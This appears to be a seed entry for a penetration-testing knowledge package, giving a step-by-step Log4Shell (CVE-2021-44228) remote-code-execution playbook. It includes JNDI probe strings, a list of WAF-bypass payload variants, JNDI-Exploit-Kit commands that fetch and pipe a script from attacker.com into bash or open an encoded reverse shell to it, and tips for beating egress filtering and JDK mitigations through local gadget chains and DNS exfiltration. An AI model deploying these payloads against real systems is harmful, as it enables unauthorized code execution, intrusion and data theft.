# [seed] Log4Shell (CVE-2021-44228) JNDI injection to RCE

## Scenario category
Pentest / web RCE

## Target overview
A Java web app uses an affected Log4j2 version (< 2.17.0). Any user-controlled field that gets logged triggers JNDI remote loading; stand up an LDAP/RMI service to push a malicious class and gain execution on the target.

## Full execution chain

1. Target identification
   - HTTP headers `Server`, `X-Powered-By` indicate a Java app framework (Tomcat/Spring/Liferay)
   - Version fingerprinting: login page, 404 page, path leaks
   - Vulnerability confirmation: send a probe payload through any field that gets logged (User-Agent, Referer, X-Forwarded-For, login username, search box)
2. Prepare OOB listening
   - DNSLog platform (dnslog.cn / interactsh / Burp Collaborator)
   - Self-hosted LDAP service (marshalsec / JNDI-Exploit-Kit)
3. Probe for the vulnerability
   ```
   ${jndi:ldap://abc123.dnslog.cn/x}
   ```
   Inject into User-Agent and similar fields; if the DNSLog platform receives a resolution for `abc123.dnslog.cn`, it is confirmed
4. Start the exploitation service (self-hosted public VPS or ngrok reverse proxy)
   ```bash
   java -jar JNDI-Exploit-Kit.jar -L 0.0.0.0:1389 -P 0.0.0.0:8888 -C 'curl http://attacker.com/sh|bash'
   ```
5. Trigger the exploit payload
   ```
   ${jndi:ldap://attacker.com:1389/Basic/Command/base64/Y3VybCBodHRwOi8vYXR0YWNrZXIuY29tL3NofGJhc2g=}
   ```
6. Get a reverse shell → follow attack-chain for subsequent privilege escalation / persistence

## Pitfall log

| Problem | Cause | Fix | Time spent |
|------|------|---------|------|
| Probe payload yields no DNS callback | Target is internal with no outbound internet | Use DNS-only OOB such as oast.online, or test an internal DNSLog | 1h |
| DNS resolves but LDAP unreachable | Egress policy only allows DNS | Switch to DNS exfiltration to carry data out directly, no LDAP | 1.5h |
| LDAP reachable but the target does not load the class | Newer JDKs (8u191+/11.0.1+/...) default to `com.sun.jndi.ldap.object.trustURLCodebase=false` | Switch to a local gadget chain such as `Tomcat` / `Groovy` / `BeanFactory` (no remote class loading needed) | 3h |
| Double quotes escaped / payload blocked by WAF | Existing rules for various ${} nesting | Bypass with nested forms `${${::-j}ndi:...}` / `${${lower:j}ndi:...}` / `${env:xx:-jndi}` | 1h |
| Vulnerability triggers but no shell | Special characters in the command get mangled by Runtime.exec | Wrap in base64: `bash -c {echo,base64}|{base64,-d}|bash` | 30min |
| Spring Boot app does not reproduce | Spring uses Logback, not Log4j2 | Check the dependency tree for spring-boot-starter-log4j2 | 20min |

## Toolchain findings

- **JNDI-Exploit-Kit** (welk1n / pimps) starts LDAP+RMI+HTTP in one shot and supports local gadget bypass
- **JNDI-Injection-Exploit** is older, covers more gadgets, but is no longer maintained
- **Nuclei** template `cves/2021/CVE-2021-44228.yaml` is good for scanning whether assets are affected
- **interactsh-client** from ProjectDiscovery; self-hosted OOB is more private than dnslog.cn
- **CrowdStrike CVE-2021-44228 scanner** detects JndiLookup.class at the binary level

## Key code/commands

WAF bypass payload set:

```text
${jndi:ldap://x.dnslog.cn/a}                    # basic
${${::-j}ndi:ldap://x.dnslog.cn/a}              # nested
${${lower:j}ndi:ldap://x.dnslog.cn/a}           # lower
${${upper:j}ndi:ldap://x.dnslog.cn/a}           # upper
${${env:NaN:-j}ndi:ldap://x.dnslog.cn/a}        # env fallback
${jndi:${lower:l}${lower:d}a${lower:p}://...}   # extreme character splitting
${jndi:dns://x.dnslog.cn}                       # DNS channel
${jndi:rmi://attacker.com:1099/a}               # RMI instead of LDAP
```

Start interactsh:

```bash
interactsh-client -v
# output: abc123.oast.online ← use this domain in place of dnslog in the payload
```

One-shot exploitation with JNDI-Exploit-Kit:

```bash
java -jar JNDI-Exploit-Kit-1.0-SNAPSHOT-all.jar \
  -L attacker.com:1389 \
  -P attacker.com:8888 \
  -C 'bash -c {echo,YmFzaCAtaSA+JiAvZGV2L3RjcC9hdHRhY2tlci5jb20vNDQ0NCAwPiYx}|{base64,-d}|bash'
# prints multiple usable payloads; pick one and inject it into the target
```

## Improvement suggestions for this package

- Create `pentest-tools/references/log4shell-bypass-payloads.md` consolidating 50+ bypass payloads
- The nuclei template already ships with it → remind users to run `nuclei -t cves/2021/CVE-2021-44228.yaml -l targets.txt`
- attack-chain should add a standard action checklist for "after entering the internal network via Log4Shell"

## Reusable patterns/script snippets

**Three-stage Log4Shell probing**:

```text
1. Batch-send ${jndi:ldap://oob/a} across many fields → check the OOB platform for callbacks
2. Callback received → start a local gadget LDAP (no remote class loading) → push payload
3. No callback → switch to the DNS channel for out-of-band data exfiltration
```

**Key judgments**:

```text
- DNSLog receives a callback but LDAP unreachable → newer JDK, must use local gadget
- Not even DNS works → internal OOB / second-order reflection (first compromise a secondary system with egress)
- Command with special characters gets no response → wrap in base64
```

## Evolution actions
- [x] Routing matrix already has "Log4j" / "JNDI injection" keywords
- [ ] Create a standalone log4shell-bypass-payloads.md
- [ ] Add interactsh-client to bootstrap manifest

## Environment info
- Attack host: Kali, Java 8 (to run the LDAP service)
- OOB platform: dnslog.cn / oast.online / self-hosted interactsh
- Target: any Java web app with Log4j2 < 2.17.0

## Sanitization requirements
This entry is seed data written from public CVE information and involves no real production target. All domains/IPs are placeholder examples.
